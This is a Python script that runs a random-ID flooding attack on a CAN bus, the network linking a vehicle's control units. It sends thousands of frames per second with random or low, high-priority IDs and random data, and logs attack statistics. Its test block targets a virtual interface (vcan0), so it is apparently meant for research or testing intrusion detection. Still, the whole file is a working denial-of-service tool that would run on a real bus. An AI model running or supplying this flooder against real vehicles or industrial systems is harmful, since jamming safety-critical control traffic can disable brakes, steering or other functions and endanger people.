import can
import time
import threading
import logging
import random
from dataclasses import dataclass

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

@dataclass
class RandomFloodConfig:
    """Configuration for random ID flooding"""
    id_min: int = 0x000
    id_max: int = 0x7FF
    message_rate: float = 4000.0
    data_length: int = 8
    duration: float = 60.0
    # Distribution parameters
    distribution: str = 'uniform'  # 'uniform', 'normal', 'exponential'
    distribution_params: dict = None

class RandomIDFloodingAttack:
    """Random identifier flooding attack"""
    
    def __init__(self, bus: can.Bus, config: RandomFloodConfig):
        self.bus = bus
        self.config = config
        self.running = False
        self.attack_thread = None
        self.messages_sent = 0
        self.id_histogram = {}  # Track which IDs were used
        self.start_time = 0
        self.stop_time = 0
    
    def _generate_random_id(self) -> int:
        """Generate random CAN ID based on distribution"""
        if self.config.distribution == 'uniform':
            # Uniform random distribution
            return random.randint(self.config.id_min, self.config.id_max)
        
        elif self.config.distribution == 'normal':
            # Normal distribution centered around middle of range
            mean = (self.config.id_min + self.config.id_max) / 2
            std_dev = (self.config.id_max - self.config.id_min) / 6  # 99.7% within range
            
            can_id = int(random.gauss(mean, std_dev))
            # Clamp to valid range
            can_id = max(self.config.id_min, min(self.config.id_max, can_id))
            return can_id
        
        elif self.config.distribution == 'exponential':
            # Exponential distribution (favors lower IDs = higher priority)
            lambda_param = 0.002  # Adjust for desired decay rate
            sample = random.expovariate(lambda_param)
            can_id = self.config.id_min + int(sample)
            can_id = min(self.config.id_max, can_id)
            return can_id
        
        else:
            # Default to uniform
            return random.randint(self.config.id_min, self.config.id_max)
    
    def _flood_loop(self):
        """Main flooding loop"""
        inter_message_delay = 1.0 / self.config.message_rate
        
        logger.info(f"Starting random ID flood: {self.config.message_rate:.1f} msg/s")
        logger.info(f"ID range: 0x{self.config.id_min:03X} - 0x{self.config.id_max:03X}")
        logger.info(f"Distribution: {self.config.distribution}")
        
        while self.running and (time.time() - self.start_time) < self.config.duration:
            try:
                # Generate random ID
                attack_id = self._generate_random_id()
                
                # Track ID usage
                self.id_histogram[attack_id] = self.id_histogram.get(attack_id, 0) + 1
                
                # Random data
                data = [random.randint(0, 255) for _ in range(self.config.data_length)]
                
                msg = can.Message(
                    arbitration_id=attack_id,
                    data=data,
                    is_extended_id=False
                )
                
                self.bus.send(msg)
                self.messages_sent += 1
                
                if self.messages_sent % 1000 == 0:
                    elapsed = time.time() - self.start_time
                    actual_rate = self.messages_sent / elapsed
                    unique_ids = len(self.id_histogram)
                    logger.info(f"Sent {self.messages_sent} messages, "
                              f"rate: {actual_rate:.1f} msg/s, "
                              f"unique IDs: {unique_ids}")
                
                time.sleep(inter_message_delay)
                
            except can.CanError as e:
                logger.error(f"CAN error: {e}")
                time.sleep(0.001)
    
    def start(self):
        """Start the attack"""
        if not self.running:
            self.running = True
            self.messages_sent = 0
            self.id_histogram.clear()
            self.start_time = time.time()
            
            self.attack_thread = threading.Thread(target=self._flood_loop, daemon=True)
            self.attack_thread.start()
            logger.info(f"Random ID attack started")
    
    def stop(self):
        """Stop the attack"""
        if self.running:
            self.running = False
            self.stop_time = time.time()
            
            if self.attack_thread:
                self.attack_thread.join(timeout=2.0)
            
            duration = self.stop_time - self.start_time
            avg_rate = self.messages_sent / duration if duration > 0 else 0
            
            logger.info(f"Random ID attack stopped after {duration:.2f} seconds")
            logger.info(f"Total messages: {self.messages_sent}")
            logger.info(f"Average rate: {avg_rate:.1f} msg/s")
            logger.info(f"Unique IDs used: {len(self.id_histogram)}")
    
    def get_statistics(self) -> dict:
        """Get detailed attack statistics"""
        if self.start_time == 0:
            return {}
        
        end_time = self.stop_time if self.stop_time > 0 else time.time()
        duration = end_time - self.start_time
        
        # Calculate ID distribution statistics
        if self.id_histogram:
            id_values = list(self.id_histogram.keys())
            id_counts = list(self.id_histogram.values())
            
            import numpy as np
            mean_id = np.average(id_values, weights=id_counts)
            std_id = np.sqrt(np.average((np.array(id_values) - mean_id)**2, weights=id_counts))
        else:
            mean_id = std_id = 0
        
        return {
            'messages_sent': self.messages_sent,
            'duration_seconds': duration,
            'average_rate': self.messages_sent / duration if duration > 0 else 0,
            'unique_ids_used': len(self.id_histogram),
            'mean_id': mean_id,
            'std_dev_id': std_id,
            'distribution_type': self.config.distribution
        }
    
    def save_id_histogram(self, filename: str):
        """Save ID usage histogram to file"""
        import csv
        
        with open(filename, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['can_id', 'count'])
            
            for can_id in sorted(self.id_histogram.keys()):
                writer.writerow([f'0x{can_id:03X}', self.id_histogram[can_id]])

# Test execution
if __name__ == "__main__":
    bus = can.interface.Bus(channel='vcan0', bustype='socketcan')
    
    config = RandomFloodConfig(
        id_min=0x000,
        id_max=0x7FF,
        message_rate=3500.0,
        data_length=8,
        duration=30.0,
        distribution='uniform'
    )
    
    attack = RandomIDFloodingAttack(bus, config)
    
    try:
        attack.start()
        time.sleep(config.duration + 1)
    except KeyboardInterrupt:
        logger.info("Interrupted by user")
    finally:
        attack.stop()
        stats = attack.get_statistics()
        
        logger.info("\n" + "=" * 80)
        logger.info("RANDOM ID ATTACK STATISTICS")
        logger.info("=" * 80)
        for key, value in stats.items():
            logger.info(f"{key}: {value}")
        
        # Save histogram
        attack.save_id_histogram('logs/attack_id_histogram.csv')
        logger.info("ID histogram saved to logs/attack_id_histogram.csv")
        
        bus.shutdown()